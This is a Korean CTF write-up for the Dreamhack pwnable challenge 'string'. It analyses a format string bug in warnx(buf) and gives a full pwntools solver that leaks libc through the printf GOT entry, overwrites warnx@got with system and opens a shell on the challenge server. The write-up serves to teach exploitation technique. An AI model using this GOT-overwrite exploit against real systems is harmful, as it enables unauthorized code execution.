# ✏️ string

> Category: pwnable

```
Arch: i386-32-little | RELRO: Partial | Canary: X | NX: O | PIE: X (0x8048000)
```

## 📄 Vulnerability & Code Analysis

메뉴 루프에서 입력(`1`)과 출력(`2`)을 무한히 반복하는 구조다.

```c
void input(char *buf) {
    printf("Input: ");
    read(0, buf, 255);        // buf[256] 이므로 overflow 아님
}

void print(char *buf) {
    warnx(buf);               // ★ 사용자 입력이 포맷 스트링 자리로 들어간다
}
```

`warnx`는 `err.h`의 에러 출력 함수로 시그니처가 `void warnx(const char *fmt, ...)` 다. 즉 `printf` 계열의 가변 인자 포맷 함수이고, 첫 인자를 포맷 스트링으로 해석한다. `warnx("%s", buf)`로 써야 할 것을 `warnx(buf)`로 써서 **Format String Bug (FSB)** 가 발생한다.

### 오프셋 측정

```python
input(b'AAAA|%p|%p|%p|%p|%p|%p\n')
# string: AAAA|0xff8f1898|0x804881f|0xff8f1794|0x2|0x41414141|0x7c70257c
```

5번째 인자 자리에서 `0x41414141`이 나온다. 즉 `buf`의 앞 4바이트가 곧 5번째 인자이며, 6번째(`0x7c70257c` = `"|%p|"`)가 그 뒤로 이어진다. **offset = 5**.

정리하면 primitive는 이렇다.

> `buf` 안에 주소를 직접 박고 `%5$s` / `%5$n`으로 가리키면 **임의 주소 읽기 + 임의 주소 쓰기**, 그리고 메뉴 루프 덕분에 **반복 가능**.

## 🗡️ Exploit / Solver Strategy

### 1. 타겟 선정 — 왜 `warnx@got`인가

- **Partial RELRO** → `.got.plt`가 쓰기 가능.
- **No PIE** → 바이너리가 `0x8048000`에 고정 로드되므로 `e.got[...]`를 상수로 쓸 수 있다. PIE였다면 코드 베이스 leak이 선행돼야 한다.
- **NX enabled** → 쉘코드를 올려 점프하는 길은 막혀 있다. 덮어쓸 값은 libc 안의 함수여야 한다.

그래서 GOT는 가능한데, **어느 엔트리**인지가 핵심이다. 기준은 "덮은 뒤 **인자까지 내가 통제**할 수 있는가".

- `printf@got` → 호출부 인자가 `"1. Input\n"`, `"> "` 같은 고정 문자열이다. 흐름은 가로채지만 실행할 명령을 고를 수 없다.
- `warnx@got` → 호출부가 `warnx(buf)`, **인자가 내 입력 그 자체**다.

따라서 `warnx@got`를 `system`으로 덮고 `buf = "/bin/sh"` 로 두면 `system("/bin/sh")`가 된다.

### 2. 방해물 — ASLR

쓸 곳(`e.got['warnx']`)은 알지만 쓸 값(`system`)은 모른다. ASLR로 libc 로드 주소가 매번 바뀌기 때문이다. 다만 libc는 통째로 옮겨지므로 **libc 내부 주소 하나**만 알면 base를 역산할 수 있다.

여기서 흔히 헷갈리는 지점: 배포된 `libc.so.6` 파일은 *오프셋*만 알려주고, 실행 중 실제 주소는 알려주지 않는다. 그리고 GOT 엔트리의 *주소*는 알지만 그 안의 *값*은 읽어봐야 안다. **"GOT를 읽는다" = "libc leak"** 이며, 둘은 같은 작업이다.

lazy binding 때문에 **이미 호출된 적 있는** 함수의 GOT를 읽어야 한다. 루프에서 매번 불리는 `printf`가 적격이다. (`system`처럼 한 번도 안 불린 엔트리는 PLT 스텁 주소가 들어 있다.)

```python
input(p32(e.got['printf']) + b'%5$s')
leak = u32(print_().split(b': ')[1][4:8])
libc.address = leak - libc.symbols['printf']
```

`[4:8]`인 이유: `buf` 앞 4바이트는 포맷 스트링의 일반 문자이기도 해서 `warnx`가 **그대로 출력**한다. 출력 앞 4바이트는 `printf@got` 주소 자신이고, leak은 그 뒤 4바이트다.

### 3. 쓰기 — 4바이트를 한 번에 쓰지 않는다

`%n`은 "지금까지 출력한 문자 수"를 쓴다. `system` 주소(`0xf7df3950` 급)만큼 출력하는 건 비현실적이다. 그래서 크기를 쪼갠다.

- `%hn` → 2바이트만 쓴다 (최대 65535자 출력)
- `%hhn` → 1바이트만 쓴다

하위 2바이트 / 상위 2바이트를 작은 값부터 순서대로 쓰고 `%c` 패딩으로 차이를 메우면 된다. 이 계산(주소 배치, 패딩 순서, 정렬)은 pwntools `fmtstr_payload(offset, {addr: value}, write_size='short')`가 해준다.

```python
input(fmtstr_payload(5, {e.got['warnx']: libc.symbols['system']}, write_size='short'))
print_()        # 이 warnx 호출이 실제 쓰기를 수행한다
```

이 `print_()` 시점에는 `warnx@got`가 아직 원본이라 진짜 `warnx`가 돌면서 `%hn`을 처리한다. GOT는 그 호출 *중에* 바뀌므로 **다음** 메뉴 2번부터 `system`이 된다.

마지막으로 `buf`에 `/bin/sh`를 넣는다. `input()`이 `buf`를 지우지 않아 포맷 스트링 찌꺼기가 뒤에 남으므로 **널바이트로 끊어준다**.

```python
input(b'/bin/sh\x00')
p.sendlineafter(b'> ', b'2')     # warnx(buf) == system("/bin/sh")
```


## 💻 Final Payload or Solver

```python
from pwn import *

context.arch = 'i386'

p = remote("host3.dreamhack.games", 8328)
e = ELF('./string')
libc = ELF('./libc.so.6')

def input(payload):
    p.sendlineafter(b'> ', b'1')
    p.sendafter(b'Input: ', payload)

def print_():
    p.sendlineafter(b'> ', b'2')
    return p.recvline()

# 1) libc leak — 이미 호출된 printf의 GOT를 읽는다
input(p32(e.got['printf']) + b'%5$s')
leak = u32(print_().split(b': ')[1][4:8])
libc.address = leak - libc.symbols['printf']
log.info('libc   = %#x', libc.address)
log.info('system = %#x', libc.symbols['system'])

# 2) warnx@got <- system (2바이트씩 2회)
input(fmtstr_payload(5, {e.got['warnx']: libc.symbols['system']}, write_size='short'))
print_()

# 3) buf = "/bin/sh" 로 두고 warnx(buf) => system("/bin/sh")
input(b'/bin/sh\x00')
p.sendlineafter(b'> ', b'2')

p.interactive()
```

## 🏳️ cat flag

```
$ id
uid=1000(string) gid=1000(string) groups=1000(string)
$ cat flag
DH{**************** redacted ****************}
```

## 🔑 Key Takeaways

- `warnx`, `syslog`, `err` 등 **가변 인자 포맷 함수는 전부 FSB 후보**다. `printf`만 찾으면 놓친다.
- FSB는 "임의 읽기/쓰기" primitive일 뿐이고 GOT는 그 쓰기를 받을 후보 중 하나다. 타겟은 **보호 기법(RELRO/PIE/NX)** 과 **인자 통제 가능성**을 보고 고른다.
- GOT overwrite 대상은 "자주 불리는 함수"가 아니라 **"인자가 내 통제 하에 있는 호출부의 함수"** 다.
- leak 대상 GOT는 **이미 한 번 호출된** 함수여야 한다 (lazy binding).
- `%n`은 쓰기, `%p`/`%s`는 읽기. 큰 값은 `%hn`(2바이트) / `%hhn`(1바이트)로 쪼개 쓴다.
